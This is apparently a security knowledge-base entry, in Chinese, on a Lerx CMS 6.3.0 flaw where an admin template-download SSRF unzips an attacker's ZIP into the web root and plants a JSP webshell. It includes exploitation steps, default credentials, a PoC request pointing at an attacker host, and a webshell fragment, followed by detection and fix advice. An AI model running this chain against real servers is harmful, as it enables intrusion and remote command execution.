---
id: web-java-component-lerx-templet-download-ssrf-zip-unzip-jsp-shell
title: Lerx CMS 6.3.0 后台模板下载 SSRF + ZIP 解压落 Web 目录 GetShell：downloadRemote 无来源校验下载任意 URL，解压到 templates/portal 后冰蝎连接 shell.jsp
type: scenario
domain: web
path: web/java/component
technique: lerx-templet-download-ssrf-zip-unzip-jsp-webshell
tags:
- web
- java
- lerx
- cms
- ssrf
- zip
- unzip
- webshell
- jsp
- tomcat
- beholder
status: verified
cve: []
severity: high
confidence: high
affected_versions: Lerx CMS v6.3.0（原文分析与复现的 lerx_v6.3.0）
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V991
  verified_at: '2026-11-21T16:32:53+08:00'
  notes: 已对照原文核对：13张图片逐张读取，remote.jsp down(uri)→action_albgenere_templet/downloadRemote 前端拼接、TempletMainPortalHandler downRemote 的 @Token/admin 校验、URL 无来源校验下载、FileZip.unzip 解压到 templates/portal、FileUtil.enable 可读、shell.zip 经 SimpleHTTPServer 被目标 GET、shell.jsp 落地 tomcat 9.0.33 webapps/ROOT、冰蝎 v2.0.1 密码 pass 连接、whoami=desktop-bfsbgq0\heptagram，均与原文及截图一致；affected_versions 按原文 lerx_v6.3.0 保留；dedup 仅自身命中，SiteServer/jeeWMS/ClassCMS/MCMS 等 ZIP 解压链为不同产品与入口，不删除
url: /docs/web/java/component/web-java-component-lerx-templet-download-ssrf-zip-unzip-jsp-shell/
draft: false
kb_aliases:
- Lerx SSRF GetShell
- Lerx 模板加载 SSRF
- downloadRemote SSRF
- Lerx 6.3.0 漏洞
- TempletMainPortalHandler
- 模板 ZIP 解压写 JSP
- 后台模板下载拿 shell
---

## 一句话结论

Lerx CMS v6.3.0 后台"模板加载/云模板市场"的 `downRemote` 接口对 `url` 参数不做任何来源校验就由服务端下载任意 URL，并把下载内容当作模板 ZIP 解压到 Web 根目录下的 `templates/portal/`；攻击者用一个含冰蝎 `shell.jsp` 的 ZIP 冒充模板，即可把 JSP 木马写进 Web 目录，随后连接 `/templates/portal/shell.jsp` 获得 Tomcat 权限的命令执行。

## 原理

- **入口与鉴权**：`TempletMainPortalHandler.java` 中 `@RequestMapping("/downRemote")` 的 `downRemote(String url, String folder)` 标注了 `@Token(csrf = true, mark = "template-<downRemote>", admin = true, ...)`，即需要管理员会话与 CSRF token；前端 `remote.jsp` 的 `down(uri)` 函数先对用户填写的模板地址发 AJAX 取回真实下载地址，再拼出 `${contextPath}/action_albgenere_templet/downloadRemote?url=<fileUri>` 发起下载；实际抓包命中的是 `/action_portal_templet/downloadRemote?url=...`（同属模板模块的多个 handler）。
- **SSRF**：handler 里 `URL urlfile = new URL(url); HttpURLConnection httpUrl = (HttpURLConnection) urlfile.openConnection(); httpUrl.connect();` 后直接 `BufferedInputStream` 读取响应并写入本地文件，全程没有对协议、主机、内网地址做任何白名单/黑名单校验——只要 url 非空就以服务器身份发起请求，攻击者可指向自己的 HTTP 服务，也可指向内网地址（原文只演示前者）。
- **下载内容被当作模板解压**：下载完成后代码取 `path = FileUtil.appPath()`，`templatePortalDir = messageSource.getMessage("templet.portal.dir", null, "templates/portal", null)`，拼出 `respath = path + File.separator + templatePortalDir + File.separator`，然后 `FileZip.unzip(f, respath, urllist)` 把 ZIP 解压到 Web 应用的 `templates/portal/` 目录；随后只对 `.portal` 文件建数据库记录、删除 `.md5`/`.security`，并不校验或删除解出来的 `.jsp` 等其他文件。
- **落地即可执行**：Tomcat 以应用根目录为 Web 根（原文为 `webapps/ROOT/templates/portal/shell.jsp`），解压出的 JSP 位于 Web 可访问路径；`FileUtil.enable(respath)` 还会把解压目录设为可读。因此"下载模板"这一步等价于攻击者向 Web 目录任意写文件——ZIP 内文件名直接决定落地路径（未做 Zip Slip 处理时也可用 ../，原文未测试该变体）。
- **完整因果链**：后台模板功能的设计假设是"模板来自可信服务商"，URL 由管理员填写；但服务端只验证了"是管理员"，没有验证"来源可信、内容是模板"，而模板本身是 ZIP + 可执行 JSP 的混合体，于是 SSRF 直接升级为可执行 WebShell。

## 触发条件

- 目标为 Lerx CMS v6.3.0（原文版本），能访问后台登录页 `/action_admin/login`。
- 持有管理员权限：原文使用 `lerx/ilovelerx` 登录成功（默认口令）；请求还需带 `@Token(csrf=true)` 对应的 token（正常后台页面操作会自动带上，抓包重放即可）。
- 攻击者的模板 ZIP 可被目标服务器出网访问（HTTP 服务即可），或可指定到目标可路由的内网地址。
- 目标 Web 根存在 `templates/portal/` 目录（应用默认部署即存在），且 Tomcat/容器会执行该目录下的 JSP。

## 利用步骤

1. 制作恶意模板：用冰蝎生成 `shell.jsp`，把它放在 ZIP 根目录（不套子目录），打包为 `shell.zip`；这样解压后文件正好落在 `templates/portal/shell.jsp`。
2. 在攻击机启动 HTTP 服务：`python2 -m SimpleHTTPServer 1234`（原文环境为 Python2，Python3 用 `python3 -m http.server 1234`）。
3. 用管理员账号登录后台，进入"模板管理 → 网站门户模板列表"，点"云端模板市场"选择一个模板后点"获取"，Burp 抓包得到 `POST /action_portal_templet/downloadRemote?url=http://www.lerx.com/temp/portal/download_2.zip`。
4. 把 `url` 改为攻击者地址 `http://<攻击机>:1234/shell.zip`，放行请求；攻击机 HTTP 日志出现目标服务器对 `/shell.zip` 的 GET，证明 SSRF 成立且文件已被下载解压。
5. 访问/连接 `http://<目标>:8080/templates/portal/shell.jsp`：冰蝎客户端（原文 v2.0.1）新增连接，URL 填该地址、密码 `pass`、类型 jsp，连接成功后进入命令行/文件管理。
6. 执行 `whoami` 等命令验证（原文返回运行 Tomcat 的 `desktop-bfsbgq0\heptagram`），完成 GetShell 与后续横向。

## PoC

```text
# 1) 模板 ZIP 内容（ZIP 根目录直接放木马）
shell.zip
└── shell.jsp          # 冰蝎 JSP 马，页面首行示例：
                       # <%@page import="java.util.*,javax.crypto.*,javax.crypto.spec.*"%><%!class U extends ClassLoader{U(ClassLoader c){super(c);}public Class g(byte[] b){return super.defineClass(b,0,b.length);}}%>...

# 2) 攻击者托管
python3 -m http.server 1234

# 3) 后台抓包改 URL（带管理员 Cookie + CSRF token）
POST /action_portal_templet/downloadRemote?url=http://192.168.202.86:1234/shell.zip HTTP/1.1
Host: 192.168.174.209:8080
X-Requested-With: XMLHttpRequest
Cookie: copyTips=2; JSESSIONID=<管理员会话>
Content-Length: 0

# 4) 攻击机日志（SSRF 证据）
192.168.202.86 - - [02/Jun/2020 09:59:06] "GET /shell.zip HTTP/1.1" 200 -

# 5) 落地文件与连接
E:\...\apache-tomcat-9.0.33\webapps\ROOT\templates\portal\shell.jsp
冰蝎 URL: http://192.168.174.209:8080/templates/portal/shell.jsp  密码: pass
```

## 变体与关联

- 变体：`url` 也可指向内网 HTTP 服务，利用服务端网络位置探测/攻击内网（原文未演示）；返回内容只要能被当作 ZIP 解压即可，也可构造内网已有的 ZIP 资源。
- 变体：ZIP 条目若使用 `../` 等相对路径，可能把文件解压到 `templates/portal/` 之外的 Web 目录甚至任意路径（取决于 `FileZip.unzip` 是否做 Zip Slip 校验），原文未测试，属可扩展方向。
- 关联：[[web-java-component-activeuc-versionctr-upload-unzip-zipslip]]（同为 Java Web 组件"上传/下载 ZIP 解压写文件"链）、[[web-java-oa-download-servlet-followup-delete-arbitrary-file]]（Java OA 下载接口的任意文件写/删）。
- 边界：原文未给出 CVE 编号，仅覆盖 Lerx v6.3.0；不同版本的 handler 路径（`action_portal_templet` / `action_albgenere_templet`）与 token 校验实现可能变化；利用需管理员会话与 CSRF token，若默认口令未改则可直接登录。

## 检测与防御

- 检测：`downloadRemote` 请求的 `url` 参数指向非官方模板域名/内网 IP；服务端进程对陌生地址发起 HTTP GET 后紧接着出现 ZIP 解压与 Web 目录新文件；`templates/portal/` 下出现 `.jsp` 等非模板扩展名文件；冰蝎类 JSP 特征（`javax.crypto` + 自定义 ClassLoader 的 defineClass）。
- 修复：下载模板时对 URL 做协议/域名白名单（仅允许官方模板服务），禁止内网地址与重定向；解压前校验 ZIP 条目扩展名与路径，禁止 `.jsp/.jspx/.war` 等可执行文件与 `../`；解压目录移出 Web 根或做只读挂载；模板包做签名校验。
- 加固：修改默认管理员口令；后台限制内网访问；对上传/下载/解压类功能统一按"不可信输入"处理；Web 容器禁止在静态模板目录执行脚本（如 Tomcat 的只读/无执行配置）。
